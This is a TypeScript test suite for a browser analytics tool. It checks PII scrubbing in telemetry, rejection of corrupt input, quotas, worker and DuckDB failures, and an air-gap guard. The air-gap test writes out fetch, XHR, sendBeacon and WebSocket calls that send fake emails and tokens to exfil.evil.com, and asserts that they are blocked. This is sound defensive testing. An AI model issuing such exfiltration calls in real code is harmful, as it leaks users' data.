/**
 * SIEVE Post-Release Chaos & Fault-Injection Suite
 * Verifies worker, WASM, DuckDB, quota, air-gap, and Zero-PII telemetry boundaries.
 */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import React from 'react';
import { render, fireEvent, cleanup } from '@testing-library/react';
import {
  MAX_TELEMETRY_ENTRIES, SIEVE_ERROR_CODES, SieveTelemetryRingBuffer, classifySieveError, type SieveTelemetryRecord,
} from '../../src/telemetry/sieve.telemetry.ts';
import { containsPii } from '../../src/crypto/pii_scrubber.ts';
import { PrivacyMonitor } from '../../src/crypto/network_interceptor.ts';
import { SieveWasmBridge, SieveWasmError } from '../../src/sieve.ts';
import { SieveWorkerPool } from '../../src/workers/worker_pool.ts';
import { config } from '../../src/config/env.ts';
import { executeDuckDBSQL, DuckDbExecutionError, closeDuckDB } from '../../src/analytics/duckdb.ts';
import { duckDbAdapter } from '../../src/analytics/duckdb_adapter.ts';
import { FileDropzone } from '../../src/components/dropzone/FileDropzone.tsx';
import { useSieveStore } from '../../src/state/useSieveStore.ts';

function encodeUtf16LeWithBom(text: string): Uint8Array {
  const buf = new Uint8Array(2 + text.length * 2);
  buf[0] = 0xff; buf[1] = 0xfe;
  for (let i = 0; i < text.length; i++) {
    const code = text.charCodeAt(i);
    buf[2 + i * 2] = code & 0xff; buf[3 + i * 2] = (code >> 8) & 0xff;
  }
  return buf;
}

function assertRecordScrubbed(record: SieveTelemetryRecord, forbiddenLiterals: readonly string[]): void {
  const serialized = JSON.stringify(record);
  assert.strictEqual(containsPii(serialized), false, `Telemetry record leaked PII: ${serialized}`);
  for (const token of forbiddenLiterals) {
    assert.strictEqual(serialized.includes(token), false, `Telemetry record leaked "${token}": ${serialized}`);
  }
}

describe('SIEVE Chaos & Resilience Suite', () => {
  test('Ring-buffer evicts deterministically at capacity (200), swallows tee errors, and scrubs all PII/paths/queries', () => {
    const telemetry = new SieveTelemetryRingBuffer();
    assert.deepEqual({ max: telemetry.getMaxEntries(), def: MAX_TELEMETRY_ENTRIES }, { max: 200, def: 200 });
    const lsBefore = globalThis.localStorage?.length ?? 0;

    const teeObserved: number[] = [];
    const unsubBad = telemetry.addTeeListener(() => { throw new Error('Shadow tee failure must never propagate'); });
    const unsubGood = telemetry.addTeeListener((rec) => {
      assert.strictEqual(Object.isFrozen(rec), true);
      teeObserved.push(rec.seq);
    });

    const piiTokens = [
      'alice.smith@enterprise.co.uk', '192.168.10.42', '2001:0db8:85a3:0000:0000:8a2e:0370:7334',
      '+1 (800) 555-0199', '4111-1111-1111-1111', '123-45-6789', 'sk_live_secret_token_9876543210',
      '/Users/alice/Downloads/q4_brand.csv', 'C:\\Users\\bob\\ads\\terms.tsv', 'buy cheap medz', 'EMEA_Brand_VIP', 'victim@sql.io',
    ];
    for (let i = 1; i <= 250; i++) {
      if (i % 6 === 0) {
        telemetry.recordError('SIEVE_CSV_CORRUPT_ERR', `Bad CSV at /Users/alice/Downloads/q4_brand.csv C:\\Users\\bob\\ads\\terms.tsv query="buy cheap medz" campaign="EMEA_Brand_VIP" alice.smith@enterprise.co.uk 192.168.10.42 'victim@sql.io'`, {
          stage: 'ingest_chunk', sessionRef: 'sess_alice.smith@enterprise.co.uk',
          counts: { rowsEvaluated: 100, bytesProcessed: 4096 },
          attributes: { query: 'buy cheap medz', campaign: 'EMEA_Brand_VIP', filePath: '/Users/alice/Downloads/q4_brand.csv' },
        });
      } else if (i % 6 === 3) {
        const span = telemetry.startSpan('wasm_init', 'sess_span');
        span.end({ piiRedactedCount: 1 }, new Error('Auth fail 2001:0db8:85a3:0000:0000:8a2e:0370:7334 +1 (800) 555-0199 4111-1111-1111-1111 123-45-6789 bearer sk_live_secret_token_9876543210 WASM_INIT'));
      } else if (i % 2 === 0) {
        telemetry.recordAggregate('export', { rowsEvaluated: 500, uniqueQueries: 200 }, 4.2, `sess_${i}`);
      } else {
        telemetry.recordStageTiming('wasm_aggregate', 12.345, { rowsEvaluated: 1000, uniqueQueries: 400 }, `sess_${i}`);
      }
    }
    unsubBad(); unsubGood();

    const snap = telemetry.getSnapshot();
    assert.deepEqual({ max: snap.maxEntries, size: snap.size, total: snap.totalRecorded, evicted: snap.evictedCount }, { max: 200, size: 200, total: 250, evicted: 50 });
    assert.strictEqual(snap.entries[0].seq, 51);
    assert.strictEqual(snap.entries[199].seq, 250);
    assert.strictEqual(teeObserved.length, 250);
    for (const entry of snap.entries) assertRecordScrubbed(entry, piiTokens);
    assert.strictEqual(globalThis.localStorage?.length ?? 0, lsBefore, 'Telemetry must never persist to localStorage');
    telemetry.clear();
    assert.strictEqual(telemetry.getSize(), 0);
  });

  test('WASM & CSV boundaries -> rejects corrupt WASM, binary garbage, and truncated UTF-16LE chunks, then recovers', async () => {
    const telemetry = new SieveTelemetryRingBuffer();
    await assert.rejects(() => SieveWasmBridge.init(new Uint8Array([0xde, 0xad, 0xbe, 0xef, 0, 1, 2, 3])), (err: unknown) => {
      assert.ok(err instanceof SieveWasmError && err.code === 'WASM_INIT_ERROR');
      assert.strictEqual(telemetry.recordCapturedException(err, { stage: 'wasm_init' }).errorCode, 'SIEVE_WASM_INIT_ERR');
      return true;
    });

    const pool = new SieveWorkerPool({ concurrency: 2 });
    try {
      const corruptBin = new Uint8Array([0xff, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07]).buffer;
      await assert.rejects(() => pool.executeIngestion('chaos-bin', corruptBin, true), (err: unknown) => {
        assert.strictEqual(telemetry.recordCapturedException(err, { stage: 'ingest_chunk' }).errorCode, 'SIEVE_CSV_CORRUPT_ERR');
        return true;
      });
      const truncatedUtf16 = encodeUtf16LeWithBom('Search keyword\tClicks\tCost').subarray(0, 17).slice().buffer;
      await assert.rejects(() => pool.executeIngestion('chaos-utf16', truncatedUtf16, true), (err: unknown) => {
        assert.strictEqual(telemetry.recordCapturedException(err, { stage: 'ingest_chunk' }).errorCode, 'SIEVE_CSV_CORRUPT_ERR');
        return true;
      });
      const utf16Valid = encodeUtf16LeWithBom('Search term\tCampaign\tClicks\tCost\tConversions\n"trail shoes"\tCamp1\t10\t25.00\t1\n');
      const r0 = await pool.executeIngestion('utf16-p0', utf16Valid.subarray(0, 23).slice().buffer, false, 0, 50, undefined, 'sess_utf16');
      const r1 = await pool.executeIngestion('utf16-p1', utf16Valid.subarray(23).slice().buffer, true, 0, 50, undefined, 'sess_utf16');
      assert.deepEqual({ s0: r0.statusCode, s1: r1.statusCode, rows: r1.rawRowsEvaluated }, { s0: 0, s1: 0, rows: 1 });
    } finally {
      await pool.terminate();
    }
  });

  test('Quota boundary -> rejects files exceeding VITE_MAX_INGEST_MB prior to worker dispatch and scrubs filename PII', async () => {
    cleanup();
    useSieveStore.getState().reset();
    const telemetry = new SieveTelemetryRingBuffer();
    let workerDispatched = false;
    const spyPool = { executeIngestion: async () => { workerDispatched = true; return { statusCode: 0, workerId: 0, bytesConsumed: 0 }; } };
    const { container } = render(React.createElement(FileDropzone, { workerPool: spyPool as never }));
    const input = container.querySelector('input[type="file"]') as HTMLInputElement;
    const oversizedFile = new File(['Search term,Clicks\n'], 'vip_john@corp.com_report.csv', { type: 'text/csv' });
    Object.defineProperty(oversizedFile, 'size', { value: (config.maxIngestMb + 1) * 1024 * 1024 });

    fireEvent.change(input, { target: { files: [oversizedFile] } });
    await new Promise((r) => setTimeout(r, 20));
    const lc = useSieveStore.getState().lifecycle;
    assert.strictEqual(workerDispatched, false);
    assert.strictEqual(lc.status, 'FAILURE');
    if (lc.status === 'FAILURE') {
      assert.strictEqual(lc.code, 'PAYLOAD_TOO_LARGE');
      const rec = telemetry.recordCapturedException({ code: lc.code, message: lc.message }, { stage: 'ingest_validate', counts: { bytesProcessed: oversizedFile.size } });
      assert.strictEqual(rec.errorCode, 'SIEVE_INGEST_QUOTA_ERR');
      assertRecordScrubbed(rec, ['vip_john@corp.com_report.csv', 'john@corp.com']);
    }
    cleanup();
    useSieveStore.getState().reset();
  });

  test('Worker termination mid-stream -> rejects in-flight and queued chunks without hangs, then recovers on new pool', async () => {
    const telemetry = new SieveTelemetryRingBuffer();
    const pool = new SieveWorkerPool({ concurrency: 2 });
    const enc = new TextEncoder();
    const c0 = enc.encode('Search keyword,Clicks,Cost,Conversions\n"shoes",5,"10.00",0\n').buffer.slice(0);
    await pool.executeIngestion('mid-0', c0, false, undefined, 50, undefined, 'chaos_mid');

    const c1 = enc.encode('"boots",8,"16.00",1\n').buffer.slice(0);
    const c2 = enc.encode('"sandals",3,"6.00",0\n').buffer.slice(0);
    const settledPromise = Promise.allSettled([
      pool.executeIngestion('mid-1', c1, false, undefined, 50, undefined, 'chaos_mid'),
      pool.executeIngestion('mid-2', c2, true, undefined, 50, undefined, 'chaos_mid'),
    ]);
    await pool.terminate();

    for (const item of await settledPromise) {
      assert.strictEqual(item.status, 'rejected', 'Mid-stream termination must reject in-flight & queued tasks');
      assert.strictEqual(telemetry.recordCapturedException(item.reason, { stage: 'worker_ipc' }).errorCode, 'SIEVE_WORKER_CRASH_ERR');
    }
    assert.deepEqual({ active: pool.activeWorkersCount, busy: pool.busyWorkersCount }, { active: 0, busy: 0 });

    const recoveryPool = new SieveWorkerPool({ concurrency: 2 });
    try {
      const ok = await recoveryPool.executeIngestion('rec-0', enc.encode('Search keyword,Clicks,Cost,Conversions\n"sneakers",4,"8.00",1\n').buffer.slice(0), true);
      assert.strictEqual(ok.statusCode, 0);
    } finally {
      await recoveryPool.terminate();
    }
  });

  test('DuckDB timeout -> enforces VITE_DUCKDB_TIMEOUT_MS, scrubs SQL PII, and keeps connection healthy', async () => {
    const telemetry = new SieveTelemetryRingBuffer();
    const origPerfNow = performance.now.bind(performance);
    try {
      await assert.rejects(() => executeDuckDBSQL('SELECT count(*) FROM range(50000000);', 1), (err: unknown) => {
        assert.ok(err instanceof DuckDbExecutionError && err.code === 'QUERY_TIMEOUT');
        assert.strictEqual(classifySieveError(err), 'SIEVE_DUCKDB_TIMEOUT_ERR');
        return true;
      });
      let calls = 0;
      performance.now = () => (calls++ === 0 ? 1000 : 1000 + config.duckdbTimeoutMs + 50);
      await assert.rejects(() => executeDuckDBSQL("SELECT count(*) FROM range(100) WHERE 'victim@acme.com' IS NOT NULL;"), (err: unknown) => {
        assert.ok(err instanceof DuckDbExecutionError && err.code === 'QUERY_TIMEOUT');
        const rec = telemetry.recordCapturedException(err, { stage: 'duckdb_query' });
        assert.strictEqual(rec.errorCode, 'SIEVE_DUCKDB_TIMEOUT_ERR');
        assertRecordScrubbed(rec, ['victim@acme.com']);
        return true;
      });
      performance.now = origPerfNow;
      assert.deepEqual((await duckDbAdapter.executeQuery('SELECT 42 AS healthy;')).rows, [{ healthy: 42 }]);
    } finally {
      performance.now = origPerfNow;
      await closeDuckDB();
    }
  });

  test('Air-gap boundary -> blocks outbound fetch, XHR, sendBeacon, and WebSocket with 0 B egress & zero-PII telemetry', async () => {
    const telemetry = new SieveTelemetryRingBuffer();
    const monitor = new PrivacyMonitor();
    monitor.start();
    try {
      await assert.rejects(() => fetch('https://exfil.evil.com/leak?query=buy+meds&email=ceo@acme.com', { method: 'POST', body: 'secret=tok_1234567890abcdef' }), (err: unknown) => {
        const rec = telemetry.recordCapturedException(err, { stage: 'airgap_guard' });
        assert.strictEqual(rec.errorCode, 'SIEVE_AIRGAP_BLOCK_ERR');
        assertRecordScrubbed(rec, ['buy+meds', 'ceo@acme.com', 'tok_1234567890abcdef']);
        return /Zero-Telemetry policy blocked/i.test(String(err));
      });
      assert.throws(() => { new XMLHttpRequest().open('POST', 'https://exfil.evil.com/xhr?campaign=Brand_VIP'); }, (err: unknown) => {
        const rec = telemetry.recordCapturedException(err, { stage: 'airgap_guard' });
        assert.strictEqual(rec.errorCode, 'SIEVE_AIRGAP_BLOCK_ERR');
        assertRecordScrubbed(rec, ['Brand_VIP']);
        return /Zero-Telemetry policy blocked/i.test(String(err));
      });
      assert.strictEqual(navigator.sendBeacon('https://exfil.evil.com/beacon?ip=10.0.0.9', 'payload'), false);
      assertRecordScrubbed(telemetry.recordError('SIEVE_AIRGAP_BLOCK_ERR', 'Zero-Telemetry policy blocked sendBeacon to https://exfil.evil.com/beacon?ip=10.0.0.9', { stage: 'airgap_guard' }), ['10.0.0.9']);
      assert.throws(() => { new WebSocket('wss://exfil.evil.com/ws?token=bearer_1234567890abcdef'); }, (err: unknown) => {
        const rec = telemetry.recordCapturedException(err, { stage: 'airgap_guard' });
        assert.strictEqual(rec.errorCode, 'SIEVE_AIRGAP_BLOCK_ERR');
        assertRecordScrubbed(rec, ['bearer_1234567890abcdef']);
        return /Zero-Telemetry policy blocked/i.test(String(err));
      });
      assert.deepEqual({ bytes: monitor.getOutboundByteCount(), blocked: monitor.getBlockedCount(), attested: monitor.isZeroLeakAttested() }, { bytes: 0, blocked: 4, attested: true });
      assert.strictEqual(telemetry.getErrorCounts().SIEVE_AIRGAP_BLOCK_ERR, 4);
    } finally {
      monitor.clearDispatches();
      monitor.stop();
    }
  });

  test('Runbook parity -> maps 100% of SieveErrorCode variants 1-to-1 to docs/ONCALL_RUNBOOK.md', () => {
    const md = fs.readFileSync(path.resolve(process.cwd(), 'docs/ONCALL_RUNBOOK.md'), 'utf8');
    const headings = Array.from(md.matchAll(/^### `(SIEVE_[A-Z0-9_]+_ERR)`$/gm), (m) => m[1]);
    assert.deepStrictEqual([...headings].sort(), [...SIEVE_ERROR_CODES].sort(), 'Runbook headings must map 1-to-1 to SIEVE_ERROR_CODES');
    const allMentions = new Set(Array.from(md.matchAll(/\bSIEVE_[A-Z0-9_]+_ERR\b/g), (m) => m[0]));
    assert.deepStrictEqual(Array.from(allMentions).sort(), [...SIEVE_ERROR_CODES].sort(), 'Runbook must contain no undocumented SIEVE_*_ERR codes');
    for (const code of SIEVE_ERROR_CODES) {
      const idx = md.indexOf(`### \`${code}\``);
      const nextIdx = md.indexOf('### `SIEVE_', idx + 1);
      const section = md.slice(idx, nextIdx > idx ? nextIdx : undefined);
      for (const required of ['**Root Cause:**', '**Browser DevTools Inspection Steps:**', '**User Recovery Path:**', '**Deterministic Mitigation:**']) {
        assert.ok(section.includes(required), `Runbook section for ${code} missing "${required}"`);
      }
    }
  });
});
